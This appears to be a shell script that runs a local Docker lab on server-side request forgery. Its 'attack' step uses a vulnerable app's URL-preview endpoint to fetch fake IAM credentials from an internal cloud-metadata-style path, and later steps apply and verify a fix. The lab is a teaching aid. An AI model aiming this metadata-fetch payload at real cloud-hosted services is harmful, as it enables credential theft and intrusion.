#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"
source ../../common/lib.sh

NET=ssrf-lab-net
IMG=python:3-slim
URL="http://localhost:5000"
INTERNAL_URL="http://internal-service:5000/latest/meta-data/iam/security-credentials/"

start_app() {  # $@ = extra docker options, e.g. -e FIXED=1
  docker run -d --name vulnerable-app "$@" --network "$NET" -p 5000:5000 \
    -v "$PWD/app.py:/app/app.py:ro" -w /app "$IMG" \
    sh -c "pip install -q flask requests && flask --app app run --host 0.0.0.0"
}

case "${1:-help}" in
  start)
    need docker curl
    say "1. Network and the internal service (NO published port)"
    docker network create "$NET"
    docker run -d --name internal-service --network "$NET" \
      -v "$PWD/internal.py:/app/internal.py:ro" -w /app "$IMG" \
      sh -c "pip install -q flask && flask --app internal run --host 0.0.0.0"
    say "2. The vulnerable app"
    start_app
    echo "Waiting for both containers to install Flask (about 20 seconds)..."
    wait_http "$URL/preview" 120
    n=0
    until curl -s "$URL/preview?url=$INTERNAL_URL" | grep -q AccessKeyId; do
      n=$((n + 2)); [ "$n" -ge 90 ] && { echo "The internal service did not come up. Run: docker logs internal-service" >&2; exit 1; }
      sleep 2
    done
    echo "Both containers are ready."
    ;;
  attack)
    say "3. Can you reach the internal service directly? (it should fail)"
    curl -s --max-time 5 "$INTERNAL_URL" || echo "Expected: the name does not resolve from your machine."
    say "4. Ask the vulnerable app to fetch it for you"
    curl -s "$URL/preview?url=$INTERNAL_URL"
    echo
    echo "Expected: the fake credentials as JSON. You borrowed the vulnerable server's position on the network."
    ;;
  fix)
    docker rm -f vulnerable-app
    start_app -e FIXED=1
    echo "Waiting for Flask to install (about 20 seconds)..."
    wait_http "$URL/preview" 120
    echo "Fixed app is up. Now run: ./lab.sh verify"
    ;;
  verify)
    say "5c. Repeat the attack"
    curl -s "$URL/preview?url=$INTERNAL_URL"
    say "5d. An ordinary public address still works (needs internet access from the container)"
    curl -s "$URL/preview?url=http://example.com" | head -n 5
    echo "Expected: 'Blocked: internal/private addresses are not allowed', then the example.com page."
    ;;
  cleanup)
    docker rm -f vulnerable-app internal-service
    docker network rm "$NET"
    ;;
  *)
    echo "Usage: ./lab.sh start | attack | fix | verify | cleanup"
    ;;
esac
